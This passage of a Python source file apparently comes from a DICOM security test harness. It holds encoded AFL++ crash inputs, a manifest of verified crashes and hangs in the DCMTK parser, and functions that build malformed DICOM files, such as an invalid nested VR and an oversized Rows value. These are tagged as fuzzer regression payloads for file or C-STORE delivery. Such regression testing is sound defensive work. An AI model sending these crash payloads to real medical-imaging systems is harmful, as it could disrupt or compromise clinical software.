        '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'
    )

    _VERIFIED_20260728_AFL_MANIFEST = (
        {
            'name': 'dcmtk_path_afl_crash_id8_alt_sec01',
            'sha256': 'efa071ac8900db2a100c66dfefcc56609fc2ef6545e77432af4bb515b359ac9a',
            'size_bytes': 3242,
            'finding': 'DCMTK-Path-Crash',
            'verified_id': '8-alt-sec01',
            'artifact_category': 'dcmtk-path-crashes',
            'status': 'ALTERNATE_ID_MATCH_FOR_MISSING_SCREENSHOT_PATH',
            'signature': 'AddressSanitizer',
            'target': 'dcmtk-parser',
            'kind': 'crash',
            'source_path': 'out/dcmtk-path-afl/sec01/crashes/id:000008',
            'copied_file': 'dcmtk-path-crashes/DCMTK-Path-Crash__ID-8-alt-sec01__id_000008_sig_11_src_000385_time_33761787_execs_1055476_op_colorization_rep_11',
            'bug_class': 'verified-dcmtk-parser-crash-or-hang',
        },
        {
            'name': 'dcmtk_path_afl_crash_id8_alt_sec02',
            'sha256': '452b0fdbef009cf3d7e4ce8e70582df01e7db7aa049176040a1a20fb0368e9c2',
            'size_bytes': 3242,
            'finding': 'DCMTK-Path-Crash',
            'verified_id': '8-alt-sec02',
            'artifact_category': 'dcmtk-path-crashes',
            'status': 'ALTERNATE_ID_MATCH_FOR_MISSING_SCREENSHOT_PATH',
            'signature': 'AddressSanitizer',
            'target': 'dcmtk-parser',
            'kind': 'crash',
            'source_path': 'out/dcmtk-path-afl/sec02/crashes/id:000008',
            'copied_file': 'dcmtk-path-crashes/DCMTK-Path-Crash__ID-8-alt-sec02__id_000008_sig_11_src_000355_time_32699792_execs_1028592_op_colorization_rep_1',
            'bug_class': 'verified-dcmtk-parser-crash-or-hang',
        },
        {
            'name': 'dcmtk_path_afl_crash_id8_alt_sec04',
            'sha256': '2130c50f20b320f4d01289c382701e4a03f2d733069c0dd74491a91b018001a1',
            'size_bytes': 1004,
            'finding': 'DCMTK-Path-Crash',
            'verified_id': '8-alt-sec04',
            'artifact_category': 'dcmtk-path-crashes',
            'status': 'ALTERNATE_ID_MATCH_FOR_MISSING_SCREENSHOT_PATH',
            'signature': 'AddressSanitizer',
            'target': 'dcmtk-parser',
            'kind': 'crash',
            'source_path': 'out/dcmtk-path-afl/sec04/crashes/id:000008',
            'copied_file': 'dcmtk-path-crashes/DCMTK-Path-Crash__ID-8-alt-sec04__id_000008_sig_11_src_000336_time_32418318_execs_1005354_op_colorization_rep_1',
            'bug_class': 'verified-dcmtk-parser-crash-or-hang',
        },
        {
            'name': 'dcmtk_path_afl_crash_id18',
            'sha256': '7b021129131ea404abe692088f8dc06b630535f362b7eebb3bebde689643a8b1',
            'size_bytes': 964,
            'finding': 'DCMTK-Path-Crash',
            'verified_id': '18',
            'artifact_category': 'dcmtk-path-crashes',
            'status': 'VERIFIED_TIMEOUT',
            'signature': 'AddressSanitizer',
            'target': 'dcmtk-parser',
            'kind': 'crash',
            'source_path': 'out/dcmtk-path-afl/main/crashes/id:000016',
            'copied_file': 'dcmtk-path-crashes/DCMTK-Path-Crash__ID-18__id_000016_sig_11_src_000339_time_213851067_execs_11768786_op_havoc_rep_1',
            'bug_class': 'verified-dcmtk-parser-crash-or-hang',
        },
        {
            'name': 'dcmtk_path_afl_crash_id50',
            'sha256': '10fff267581c000f0298b44a5e9ed165f13ad2cecc5c8e5c5752942011f79da7',
            'size_bytes': 1602,
            'finding': 'DCMTK-Path-Crash',
            'verified_id': '50',
            'artifact_category': 'dcmtk-path-crashes',
            'status': 'VERIFIED_TIMEOUT',
            'signature': 'AddressSanitizer',
            'target': 'dcmtk-parser',
            'kind': 'crash',
            'source_path': 'out/dcmtk-path-afl/sec02/crashes/id:000011',
            'copied_file': 'dcmtk-path-crashes/DCMTK-Path-Crash__ID-50__id_000011_sig_11_src_000362_time_45224479_execs_2419174_op_havoc_rep_7',
            'bug_class': 'verified-dcmtk-parser-crash-or-hang',
        },
        {
            'name': 'dcmtk_path_afl_hang_id38',
            'sha256': '34bec8e0ebb05c05c59c760ff49266c3b9affbcee1c39ac21d8dc7e24dfe4189',
            'size_bytes': 964,
            'finding': 'DCMTK-Path-Hang',
            'verified_id': '38',
            'artifact_category': 'dcmtk-path-hangs',
            'status': 'VERIFIED_TIMEOUT',
            'signature': '',
            'target': 'dcmtk-parser',
            'kind': 'hang',
            'source_path': 'out/dcmtk-path-afl/sec01/hangs/id:000000',
            'copied_file': 'dcmtk-path-hangs/DCMTK-Path-Hang__ID-38__id_000000_src_000237_time_187947701_execs_21084037_op_havoc_rep_4',
            'bug_class': 'verified-dcmtk-parser-crash-or-hang',
        },
        {
            'name': 'dcmtk_path_afl_hang_id51',
            'sha256': '75dcb677c28cc69fa9d8d810d93cd2763b5ebf2460dda24531581ce5dd664d3e',
            'size_bytes': 1004,
            'finding': 'DCMTK-Path-Hang',
            'verified_id': '51',
            'artifact_category': 'dcmtk-path-hangs',
            'status': 'VERIFIED_TIMEOUT',
            'signature': '',
            'target': 'dcmtk-parser',
            'kind': 'hang',
            'source_path': 'out/dcmtk-path-afl/sec02/hangs/id:000000',
            'copied_file': 'dcmtk-path-hangs/DCMTK-Path-Hang__ID-51__id_000000_src_000336_time_33761552_execs_1088742_op_colorization_rep_4',
            'bug_class': 'verified-dcmtk-parser-crash-or-hang',
        },
        {
            'name': 'dcmtk_path_afl_hang_id59',
            'sha256': '6c5e9aa20df546264665e9ffae2fd70d6341792997067907efcbb080cb5cab43',
            'size_bytes': 3242,
            'finding': 'DCMTK-Path-Hang',
            'verified_id': '59',
            'artifact_category': 'dcmtk-path-hangs',
            'status': 'VERIFIED_TIMEOUT',
            'signature': '',
            'target': 'dcmtk-parser',
            'kind': 'hang',
            'source_path': 'out/dcmtk-path-afl/sec03/hangs/id:000000',
            'copied_file': 'dcmtk-path-hangs/DCMTK-Path-Hang__ID-59__id_000000_src_000386_time_171078828_execs_18378031_op_havoc_rep_4',
            'bug_class': 'verified-dcmtk-parser-crash-or-hang',
        },
        {
            'name': 'dcmtk_path_afl_hang_not_shown',
            'sha256': 'b918860f3579b828a2fcadc4acc46e6447a1b19b0f773d0f14321af1c000036f',
            'size_bytes': 964,
            'finding': 'DCMTK-Path-Hang',
            'verified_id': 'not-shown',
            'artifact_category': 'dcmtk-path-hangs',
            'status': 'VERIFIED_TIMEOUT',
            'signature': '',
            'target': 'dcmtk-parser',
            'kind': 'hang',
            'source_path': 'out/dcmtk-path-afl/sec04/hangs/id:000000',
            'copied_file': 'dcmtk-path-hangs/DCMTK-Path-Hang__ID-not-shown__id_000000_src_000243_time_30325020_execs_888960_op_colorization_rep_4',
            'bug_class': 'verified-dcmtk-parser-crash-or-hang',
        },
        {
            'name': 'dcmtk_ybr_afl_crash_id74',
            'sha256': 'fa3fbd02512532c53dffce5da6491a5fcda0766d2da0d494dbae6ced6398b2b3',
            'size_bytes': 628,
            'finding': 'DCMTK-Pixel-Crash',
            'verified_id': '74',
            'artifact_category': 'dcmtk-pixel-crashes',
            'status': 'VERIFIED_TIMEOUT',
            'signature': 'AddressSanitizer',
            'target': 'dcmtk-pixel',
            'kind': 'crash',
            'source_path': 'out/dcmtk-pixel-deep-sand-v1-relaxed/main/crashes/id:000000',
            'copied_file': 'dcmtk-pixel-crashes/DCMTK-Pixel-Crash__ID-74__id_000000_sig_11_sync_sec01_src_000034',
            'bug_class': 'verified-dcmtk-pixel-image-crash-or-hang',
        },
        {
            'name': 'dcmtk_ybr_afl_crash_id82',
            'sha256': 'd40f59f04a950c892aef4a2e683e3e43b266f3f75564c0c087f72bb0c30cbd8a',
            'size_bytes': 618,
            'finding': 'DCMTK-Pixel-Crash',
            'verified_id': '82',
            'artifact_category': 'dcmtk-pixel-crashes',
            'status': 'VERIFIED_TIMEOUT',
            'signature': 'AddressSanitizer',
            'target': 'dcmtk-pixel',
            'kind': 'crash',
            'source_path': 'out/dcmtk-pixel-persistent-v1/main/crashes/id:000000',
            'copied_file': 'dcmtk-pixel-crashes/DCMTK-Pixel-Crash__ID-82__id_000000_sig_11_src_000034_time_5132_execs_89061_op_colorization_rep_4',
            'bug_class': 'verified-dcmtk-pixel-image-crash-or-hang',
        },
        {
            'name': 'dcmtk_ybr_afl_crash_id99_alt_sec01',
            'sha256': 'd176a1751d83245dffbb1111bac62af507502632da247d3ef980041d330d0342',
            'size_bytes': 854,
            'finding': 'DCMTK-Pixel-Crash',
            'verified_id': '99-alt-sec01',
            'artifact_category': 'dcmtk-pixel-crashes',
            'status': 'ALTERNATE_ID_MATCH_FOR_MISSING_SCREENSHOT_PATH',
            'signature': 'AddressSanitizer',
            'target': 'dcmtk-pixel',
            'kind': 'crash',
            'source_path': 'out/dcmtk-pixel-persistent-v2/sec01/crashes/id:000001',
            'copied_file': 'dcmtk-pixel-crashes/DCMTK-Pixel-Crash__ID-99-alt-sec01__id_000001_sig_06_src_000071_time_139728995_execs_2290335790_op_havoc_rep_2',
            'bug_class': 'verified-dcmtk-pixel-image-crash-or-hang',
        },
        {
            'name': 'dcmtk_ybr_afl_hang_id79',
            'sha256': '6b0b6147e660c702c8e9719ade60c87d8ebdc3d6d5dae2851acfda333baee4d8',
            'size_bytes': 628,
            'finding': 'DCMTK-Pixel-Hang',
            'verified_id': '79',
            'artifact_category': 'dcmtk-pixel-hangs',
            'status': 'VERIFIED_TIMEOUT',
            'signature': '',
            'target': 'dcmtk-pixel',
            'kind': 'hang',
            'source_path': 'out/dcmtk-pixel-parallel/main/hangs/id:000000',
            'copied_file': 'dcmtk-pixel-hangs/DCMTK-Pixel-Hang__ID-79__id_000000_sync_sec02_src_000035',
            'bug_class': 'verified-dcmtk-pixel-image-crash-or-hang',
        },
    )

    @staticmethod
    def _decode_b64z(value: str) -> bytes:
        return zlib.decompress(base64.b64decode(value))

    @staticmethod
    def _ui(group: int, elem: int, value: str) -> bytes:
        raw_value = value.encode('ascii', 'replace')
        if len(raw_value) % 2:
            raw_value += b'\x00'
        return struct.pack('<HH2sH', group, elem, b'UI', len(raw_value)) + raw_value

    @staticmethod
    def _cs(group: int, elem: int, value: str) -> bytes:
        raw_value = value.encode('ascii', 'replace')
        if len(raw_value) % 2:
            raw_value += b' '
        return struct.pack('<HH2sH', group, elem, b'CS', len(raw_value)) + raw_value

    @staticmethod
    def _lo(group: int, elem: int, value: str) -> bytes:
        raw_value = value.encode('ascii', 'replace')
        if len(raw_value) % 2:
            raw_value += b' '
        return struct.pack('<HH2sH', group, elem, b'LO', len(raw_value)) + raw_value

    @staticmethod
    def _pn(group: int, elem: int, value: str) -> bytes:
        raw_value = value.encode('ascii', 'replace')
        if len(raw_value) % 2:
            raw_value += b' '
        return struct.pack('<HH2sH', group, elem, b'PN', len(raw_value)) + raw_value

    @staticmethod
    def _us(group: int, elem: int, value: int) -> bytes:
        return struct.pack('<HH2sH', group, elem, b'US', 2) + struct.pack('<H', value & 0xFFFF)

    @staticmethod
    def _ob(group: int, elem: int, value: bytes) -> bytes:
        if len(value) % 2:
            value += b'\x00'
        return struct.pack('<HH2sHI', group, elem, b'OB', 0, len(value)) + value

    @staticmethod
    def _sq(group: int, elem: int, items: bytes) -> bytes:
        return struct.pack('<HH2sHI', group, elem, b'SQ', 0, 0xFFFFFFFF) + items + \
            struct.pack('<HHI', 0xFFFE, 0xE0DD, 0)

    @staticmethod
    def _item(body: bytes) -> bytes:
        return struct.pack('<HHI', 0xFFFE, 0xE000, 0xFFFFFFFF) + body + \
            struct.pack('<HHI', 0xFFFE, 0xE00D, 0)

    @staticmethod
    def _file(dataset: bytes, sop_class_uid: str = SECONDARY_CAPTURE_SOP_CLASS_UID) -> bytes:
        df = DicomFile()
        df.set_meta(
            sop_class_uid=sop_class_uid,
            sop_instance_uid='1.2.826.0.1.3680043.10.543.1',
            transfer_syntax='1.2.840.10008.1.2.1',
            implementation_version='C-SCARE-AFL',
        )
        df.dataset = dataset
        return df.encode()

    @classmethod
    def dcmtk_shared_functional_groups_path_vr(cls) -> AttackResult:
        """SharedFunctionalGroupsSequence path element with an invalid nested VR.

        Distilled from AFL++ crashes where nested path lookup into
        SharedFunctionalGroupsSequence caused
        DCMTK DcmPathProcessor crashed while traversing malformed nested SQ data.
        """
        pixel_measures = cls._sq(0x0028, 0x9110, cls._item(
            cls._lo(0x0018, 0x0050, '1.5') +
            cls._lo(0x0028, 0x0030, '0.6\\0.6')
        ))
        # (0028,9132) Frame VOI LUT Sequence encoded with an invalid VR and
        # four-byte length field, matching the AFL-discovered crash family.
        invalid_frame_voi = struct.pack('<HH2sHI', 0x0028, 0x9132, b'ZI', 0, 0)
        shared_item = cls._item(pixel_measures + invalid_frame_voi)
        dataset = b''.join([
            cls._ui(0x0008, 0x0016, SECONDARY_CAPTURE_SOP_CLASS_UID),
            cls._ui(0x0008, 0x0018, '1.2.826.0.1.3680043.10.543.2'),
            cls._cs(0x0008, 0x0060, 'OT'),
            cls._pn(0x0010, 0x0010, 'Struct^Seed'),
            cls._lo(0x0010, 0x0020, 'DCMTK-PATH-AFL'),
            cls._us(0x0028, 0x0002, 1),
            cls._cs(0x0028, 0x0004, 'MONOCHROME2'),
            cls._us(0x0028, 0x0010, 2),
            cls._us(0x0028, 0x0011, 2),
            cls._us(0x0028, 0x0100, 8),
            cls._us(0x0028, 0x0101, 8),
            cls._us(0x0028, 0x0102, 7),
            cls._us(0x0028, 0x0103, 0),
            cls._sq(0x5200, 0x9229, shared_item),
            cls._ob(0x7FE0, 0x0010, b'\x00\x40\x80\xff'),
        ])
        return AttackResult(
            name='dcmtk_shared_functional_groups_invalid_vr',
            category='fuzzer_regression',
            payload=cls._file(dataset),
            description='DCMTK path regression: invalid VR under SharedFunctionalGroupsSequence path data',
            expected_behavior='DCMTK path traversal should reject malformed nested sequence data without crashing',
            metadata={
                'source': 'AFL++ DCMTK parser saved crash',
                'target': 'dcmtk-parser',
                'bug_class': 'nested-sequence-path-invalid-vr',
                'target_func': 'DcmPathProcessor::findOrCreatePath / DcmTreeNode::readValues',
                'target_field': '(5200,9229) Shared Functional Groups Sequence / (0028,9132) Frame VOI LUT Sequence',
                'delivery_hint': 'file',
            },
        )

    @classmethod
    def dcmtk_path_afl_saved_crash(cls) -> AttackResult:
        return AttackResult(
            name='dcmtk_path_afl_saved_shared_functional_groups_crash',
            category='fuzzer_regression',
            payload=cls._decode_b64z(cls._DCMTK_PATH_AFL_CRASH_B64Z),
            description='Exact saved AFL++ DCMTK parser crash input for SharedFunctionalGroupsSequence path traversal',
            expected_behavior='DICOM parser should reject malformed nested sequence/path data without a signal',
            metadata={
                'source': 'AFL++ DCMTK parser saved crash',
                'target': 'dcmtk-parser',
                'sha256': 'CF63D58034F3D01F45BDB3438FEB706AD3E45704D069F022C2CAA8BDDD2F7768',
                'bug_class': 'nested-sequence-path-invalid-vr',
                'target_func': 'DcmPathProcessor::findOrCreatePath / DcmTreeNode::readValues',
                'target_field': '(5200,9229) Shared Functional Groups Sequence',
                'delivery_hint': 'file',
            },
        )

    @classmethod
    def dcmtk_ybr_undersized_rows_overflow(cls) -> AttackResult:
        """YBR_FULL planar image with huge Rows and undersized Pixel Data."""
        dataset = b''.join([
            cls._ui(0x0008, 0x0016, SECONDARY_CAPTURE_SOP_CLASS_UID),
            cls._ui(0x0008, 0x0018, '1.2.826.0.1.3680043.10.543.3'),
            cls._cs(0x0008, 0x0060, 'OT'),
            cls._pn(0x0010, 0x0010, 'Phase1^Pixel'),
            cls._lo(0x0010, 0x0020, 'DCMTK-VOL-AFL'),
            cls._us(0x0028, 0x0002, 3),
            cls._cs(0x0028, 0x0004, 'YBR_FULL'),
            cls._us(0x0028, 0x0006, 1),
            cls._us(0x0028, 0x0010, 36672),
            cls._us(0x0028, 0x0011, 64),
            cls._us(0x0028, 0x0100, 8),
            cls._us(0x0028, 0x0101, 8),
            cls._us(0x0028, 0x0102, 7),
            cls._us(0x0028, 0x0103, 0),
            cls._ob(0x7FE0, 0x0010, b'\x00' * 96),
        ])
        return AttackResult(
            name='dcmtk_ybr_undersized_rows_overflow',
            category='fuzzer_regression',
            payload=cls._file(dataset),
            description='DCMTK pixel regression: YBR_FULL image declares huge Rows with only 96 bytes of Pixel Data',
            expected_behavior='Image decode path should validate declared geometry against stored pixel data without crashing',
            metadata={
                'source': 'AFL++ DCMTK pixel-decode saved crash',
                'target': 'dcmtk-pixel',
                'bug_class': 'geometry-vs-pixeldata-mismatch',
                'target_field': '(0028,0010) Rows / (7FE0,0010) Pixel Data',
                'delivery_hint': 'file',
            },
        )

    @classmethod
    def dcmtk_ybr_afl_saved_crash(cls) -> AttackResult:
        return AttackResult(
            name='dcmtk_ybr_afl_saved_ybr_rows_overflow_crash',
            category='fuzzer_regression',
            payload=cls._decode_b64z(cls._DCMTK_YBR_AFL_CRASH_B64Z),
            description='Exact saved AFL++ DCMTK pixel-decode crash input for YBR_FULL undersized Pixel Data with huge Rows',
            expected_behavior='DICOM image loader should validate geometry against stored pixel data without a signal',
            metadata={
                'source': 'AFL++ DCMTK pixel-decode saved crash',
                'target': 'dcmtk-pixel',
                'sha256': 'C19126C54D790DA74B4B81DD02EFB4407A894F2CB00999C57A91D4E09A82744F',
                'bug_class': 'geometry-vs-pixeldata-mismatch',
                'target_field': '(0028,0010) Rows / (7FE0,0010) Pixel Data',
                'delivery_hint': 'file',
            },
        )

    @classmethod
    def verified_20260728_afl_findings(cls) -> Generator[AttackResult, None, None]:
        bundle = cls._decode_b64z(cls._VERIFIED_20260728_AFL_BUNDLE_B64Z)
        offset = 0
        for item in cls._VERIFIED_20260728_AFL_MANIFEST:
            size = int(item['size_bytes'])
            payload = bundle[offset:offset + size]
            offset += size
            metadata = dict(item)
            metadata.update({
                'verified_batch': 'verified-fuzzing-results-20260728',
                'source': 'verified-fuzzing-results-20260728',
                'delivery_hint': 'file',
            })
            yield AttackResult(
                name=str(item['name']),
                category='fuzzer_regression',
                payload=payload,
                description=(
                    f"Exact verified AFL++ {item['target']} {item['kind']} "
                    f"artifact {item['verified_id']} from "
                    "verified-fuzzing-results-20260728"
                ),
                expected_behavior=(
                    f"{item['target']} and C-STORE delivery should handle the "
                    "saved finding input without reproducing the verified fault"
                ),
                metadata=metadata,
            )

    @classmethod
    def all(cls) -> Generator[AttackResult, None, None]:
        yield cls.dcmtk_path_afl_saved_crash()
